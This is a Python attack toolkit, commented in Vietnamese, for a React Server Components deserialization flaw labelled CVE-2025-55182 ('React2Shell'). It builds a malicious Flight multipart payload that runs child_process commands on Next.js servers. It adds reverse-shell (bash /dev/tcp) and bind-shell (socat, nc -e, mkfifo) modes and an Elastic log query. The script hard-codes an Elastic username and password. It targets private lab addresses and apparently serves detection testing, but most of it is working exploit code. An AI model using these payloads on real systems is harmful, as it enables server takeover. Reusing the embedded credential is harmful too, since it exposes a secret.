#!/usr/bin/env python3
"""CVE-2025-55182 React2Shell — attacker toolkit (all-in-one).

Recon → exploit → reverse shell → verify Elastic.

Cách dùng:

  # 1. Recon (GET để xem app type, RSC hint)
  python rce.py --target http://10.1.50.20:4001/action --recon

  # 2. RCE chạy 1 lệnh (stdout nằm server-side, không về mình)
  python rce.py --target http://10.1.50.20:4001/action --cmd "id"

  # 3. RCE + REVERSE SHELL — chiếm interactive shell về máy attacker
  #    Trên máy attacker: mở listener trước (terminal khác)
  #       nc -lvnp 4444
  #    Sau đó:
  python rce.py --target http://10.1.50.20:4001/action --shell 10.1.60.2:4444

  # 4. Verify Elastic
  python rce.py --es --kw "__PWN_BEGIN__"
"""
import argparse
import http.client
import json
import random
import socket
import ssl
import base64
import string
import sys
import time
import urllib.request
import urllib.error
from urllib.parse import urlparse

sys.stdout.reconfigure(encoding="utf-8", errors="replace")


# ============================================================
# PAYLOAD BUILDING
# ============================================================

def build_payload(prefix):
    """Cấu trúc 5-field Flight payload — CVE-2025-55182 React2Shell."""
    return {
        "0": "$1",
        "1": {
            "status": "resolved_model",
            "reason": 0,
            "_response": "$4",
            "value": '{"then":"$3:map","0":{"then":"$B3"},"length":1}',
            "then": "$2:then",
        },
        "2": "$@3",
        "3": [],
        "4": {
            "_prefix": prefix,
            "_formData": {"get": "$3:constructor:constructor"},
            "_chunks": "$2:_response:_chunks",
        },
    }


def build_request(prefix, target, ua="Mozilla/5.0 Firefox/115.0"):
    pu = urlparse(target)
    is_https = pu.scheme == "https"
    payload = build_payload(prefix)
    b = "----atkr" + "".join(random.choices(string.ascii_letters, k=8))
    parts = [f"--{b}\r\nContent-Disposition: form-data; name=\"{k}\"\r\n\r\n{json.dumps(v)}\r\n"
             for k, v in payload.items()]
    parts.append(f"--{b}--\r\n")
    body = "".join(parts).encode()
    return {
        "host": pu.hostname,
        "port": pu.port or (443 if is_https else 80),
        "path": pu.path or "/action",
        "https": is_https,
        "body": body,
        "headers": {"Content-Type": f"multipart/form-data; boundary={b}",
                    "User-Agent": ua,
                    "Content-Length": str(len(body))},
    }


def do_post(target, prefix, timeout=10, ua="Mozilla/5.0 Firefox/115.0"):
    r = build_request(prefix, target, ua)
    print(f"[*] POST {target} ({len(r['body'])} bytes)", flush=True)
    cls = http.client.HTTPSConnection if r["https"] else http.client.HTTPConnection
    c = cls(r["host"], r["port"], timeout=timeout)
    c.request("POST", r["path"], body=r["body"], headers=r["headers"])
    try:
        resp = c.getresponse()
        data = resp.read()[:500]
        print(f"[+] HTTP {resp.status}", flush=True)
        print(f"    {data.decode('utf-8', 'replace')}", flush=True)
        resp.read()
        return resp.status, data
    except (http.client.RemoteDisconnected, socket.timeout, TimeoutError):
        print("[!] Connection hang / timeout — EXPECTED (gadget chiếm thenable)", flush=True)
        return None, b""
    except Exception as e:
        print(f"[!] Error: {e}", flush=True)
        return -1, str(e).encode()


# ============================================================
# MODES
# ============================================================

def mode_recon(target):
    print("=" * 70)
    print("RECON — GET target để check app type / RSC hint")
    print("=" * 70, flush=True)
    pu = urlparse(target)
    cls = http.client.HTTPSConnection if pu.scheme == "https" else http.client.HTTPConnection
    c = cls(pu.hostname, pu.port or (443 if pu.scheme == "https" else 80), timeout=10)
    path = pu.path.replace("/action", "") or "/"
    c.request("GET", path)
    r = c.getresponse()
    body = r.read().decode("utf-8", "replace")
    headers = {k.lower(): v for k, v in r.getheaders()}
    print(f"[+] HTTP {r.status}", flush=True)
    print(f"    Content-Type    : {headers.get('content-type', '?')}")
    print(f"    X-Powered-By    : {headers.get('x-powered-by', 'n/a')}")
    print(f"    body size       : {len(body)} bytes")

    hints = []
    if "__next_f" in body:
        hints.append("Next.js App Router — RSC + Server Actions ✅ CVE-2025-55182 exploit khả thi")
    if "next-head-count" in body:
        hints.append("Next.js Pages Router — không dùng Flight decoder ❌")
    if "_buildManifest" in body:
        hints.append("SSG / Static export — server không decode payload ❌")
    if "react-server-dom" in body.lower():
        hints.append("React Server DOM explicitly referenced ✅")

    print()
    print("Hints:")
    if hints:
        for h in hints:
            print("   •", h)
    else:
        print("   (không thấy hint rõ ràng — thử POST /action và xem response)")


def mode_cmd(target, cmd, timeout=10):
    print("=" * 70, flush=True)
    print(f"RCE — command: {cmd}", flush=True)
    print("=" * 70, flush=True)
    prefix = (
        "(function(){"
        "var cp=process.mainModule.require('child_process');"
        "console.log('__EXEC_CMD__: ' + " + json.dumps(cmd) + ");"
        "var o=cp.execSync(" + json.dumps(cmd) +
        ",{encoding:'utf8',timeout:5000});"
        "console.log('__PWN_BEGIN__\\n'+o+'\\n__PWN_END__');"
        "})();//"
    )
    do_post(target, prefix, timeout)
    print()
    print("[*] Xem log trên server (SSH): journalctl -u cve-rsc --since '1 min ago'", flush=True)
    print("[*] Xem trong Elastic: python react2shell.py --es --kw '__EXEC_CMD__'", flush=True)


def mode_shell(target, attacker_addr, timeout=15, shell_binary="/bin/bash"):
    ip, port = attacker_addr.rsplit(":", 1)
    port = int(port)
    print("=" * 70, flush=True)
    print("REVERSE SHELL — victim connects back to attacker", flush=True)
    print("=" * 70, flush=True)
    print(f"[*] Attacker IP                : {ip}", flush=True)
    print(f"[*] Attacker Port              : {port}", flush=True)
    print(f"[*] Reverse command sẽ gửi     :", flush=True)
    print(f"      bash -i >& /dev/tcp/{ip}/{port} 0>&1", flush=True)
    print()
    print("[!] MỞ LISTENER TRƯỚC — trên máy attacker (terminal khác):", flush=True)
    print(f"    nc -lvnp {port}", flush=True)
    print(f"    hoặc  socat -d -d TCP-LISTEN:{port},fork EXEC:pty,stderr", flush=True)
    print()
    print("[i] Nếu victim không route được về IP này (mạng khác VLAN),", flush=True)
    print("    dùng --bindshell thay thế (victim nghe port, attacker connect vào).", flush=True)
    print()
    input("Nhấn Enter khi đã mở listener để gửi payload... ")
    revcmd = f"bash -i >& /dev/tcp/{ip}/{port} 0>&1"
    prefix = (
        "(function(){"
        "var cp=process.mainModule.require('child_process');"
        "console.log('__EXEC_CMD__: ' + " + json.dumps(revcmd) + ");"
        "try { cp.execSync(" + json.dumps(revcmd) +
        ",{encoding:'utf8',timeout:600000,shell:'/bin/bash'}); } catch(e) { console.log('rev shell err: '+e.message); }"
        "})();//"
    )
    print(f"[*] POST reverse payload (timeout 600s để shell sống)...", flush=True)
    do_post(target, prefix, timeout=timeout)
    print()
    print("[*] Listener `nc -lvnp " + str(port) + "` sẽ connect back.", flush=True)
    print("[*] Interactive shell: whoami / id / cat /etc/passwd...", flush=True)


def mode_bindshell(target, port, timeout=20, shell_binary="/bin/bash", bind_ip="0.0.0.0"):
    """Bind shell: victim mở listener trên port, attacker Kali connect vào.

    Dùng khi mạng victim không route ngược về máy attacker (reverse shell fail).
    """
    print("=" * 70, flush=True)
    print("BIND SHELL — victim mở listener, attacker connect vào", flush=True)
    print("=" * 70, flush=True)
    print(f"[*] Victim sẽ nghe port : {port} (bind {bind_ip})", flush=True)
    print(f"[*] Attacker connect    : nc <victim-ip> {port}", flush=True)
    print()
    bindcmd = (
        "for i in 1 2 3; do "
        "command -v socat >/dev/null && { nohup socat TCP-LISTEN:%d,reuseaddr,fork EXEC:/bin/bash -i >/dev/null 2>&1 & break; }; "
        "command -v nc >/dev/null && { nohup nc -l -p %d -e /bin/bash >/dev/null 2>&1 & break; }; "
        "break; done; echo BIND_DONE"
    ) % (port, port)
    fifocmd = (
        "f=/tmp/.bk%d; mkfifo $f; "
        "nohup bash -i 2>&1 < $f | nc -l -p %d > $f & echo BIND_DONE" % (port, port)
    )
    prefix = (
        "(function(){"
        "var cp=process.mainModule.require('child_process');"
        "var c=" + json.dumps(bindcmd + " ; " + fifocmd) + ";"
        "console.log('__EXEC_CMD__: bind shell on port %d');" % port +
        "try { cp.execSync(c,{encoding:'utf8',timeout:15000,shell:'/bin/bash'}); } "
        "catch(e) { console.log('bind err: '+e.message); }"
        "})();//"
    )
    print(f"[*] POST bind-shell payload (victim sẽ nghe :{port})...", flush=True)
    do_post(target, prefix, timeout=timeout)
    print()
    print(f"[*] Trên máy attacker:  nc <victim-ip> {port}", flush=True)
    print("[*] Interactive shell: whoami / id / cat /etc/passwd...", flush=True)


def mode_esquery(kw, since, size):
    """Query Elastic — dùng credential từ lab (hard-code, không commit)."""
    H = {
        "Authorization": "Basic " + base64.b64encode(b"elastic:9RgTFME7n=mGDMCydT4z").decode(),
        "Content-Type": "application/json",
    }
    ES = "https://10.1.10.10:9200"
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    q = {"query": {"bool": {"must": [
            {"match_phrase": {"message": kw}}],
            "filter": [{"range": {"@timestamp": {"gte": f"now-{since}m"}}}]}},
         "size": size, "sort": [{"@timestamp": {"order": "desc"}}]}
    req = urllib.request.Request(ES + "/logs-*/_search", method="POST",
                                 headers=H, data=json.dumps(q).encode())
    with urllib.request.urlopen(req, timeout=45, context=ctx) as r:
        d = json.loads(r.read())
    print("=" * 70, flush=True)
    print(f"ES search: kw={kw!r} since={since}m", flush=True)
    print(f"Hits: {d.get('hits', {}).get('total')}", flush=True)
    print("=" * 70, flush=True)
    for h in d.get("hits", {}).get("hits", []):
        s = h["_source"]
        ts = s.get("@timestamp")
        ds = (s.get("data_stream") or {}).get("dataset", "-")
        msg = (s.get("message") or "")[:300]
        print(f"  {ts} | ds={ds} | {msg}")


# ============================================================
# MAIN
# ============================================================

def main():
    ap = argparse.ArgumentParser(
        description=__doc__,
        formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--target", help="URL của RSC Flight endpoint, ví dụ http://10.1.50.20:4001/action")
    ap.add_argument("--recon", action="store_true", help="GET target để check app type")
    ap.add_argument("--cmd", help="lệnh shell muốn chạy (không interactive)")
    ap.add_argument("--shell", metavar="IP:PORT", help="Reverse shell tới attacker, ví dụ 10.1.60.2:4444")
    ap.add_argument("--bindshell", metavar="PORT", type=int,
                    help="Bind shell: victim nghe PORT, attacker nc vào. Dùng khi victim không route ngược về attacker")
    ap.add_argument("--shell-bin", default="/bin/bash", help="shell path (default /bin/bash)")
    ap.add_argument("--es", action="store_true", help="chế độ query Elastic (dùng --kw)")
    ap.add_argument("--kw", help="keyword để query Elastic")
    ap.add_argument("--since", type=int, default=60, help="minutes lookback cho --es")
    ap.add_argument("--size", type=int, default=10, help="max records cho --es")
    ap.add_argument("--timeout", type=int, default=12, help="HTTP timeout giây")
    args = ap.parse_args()

    if args.es:
        if not args.kw:
            print("[!] Cần --kw cho chế độ --es")
            return
        mode_esquery(args.kw, args.since, args.size)
        return

    if not args.target:
        print(__doc__)
        return

    if args.recon:
        mode_recon(args.target)
        return

    if args.shell:
        mode_shell(args.target, args.shell, args.timeout, args.shell_bin)
        return

    if args.bindshell:
        mode_bindshell(args.target, args.bindshell, args.timeout, args.shell_bin)
        return

    if args.cmd:
        mode_cmd(args.target, args.cmd, args.timeout)
        return

    print(__doc__)


if __name__ == "__main__":
    main()
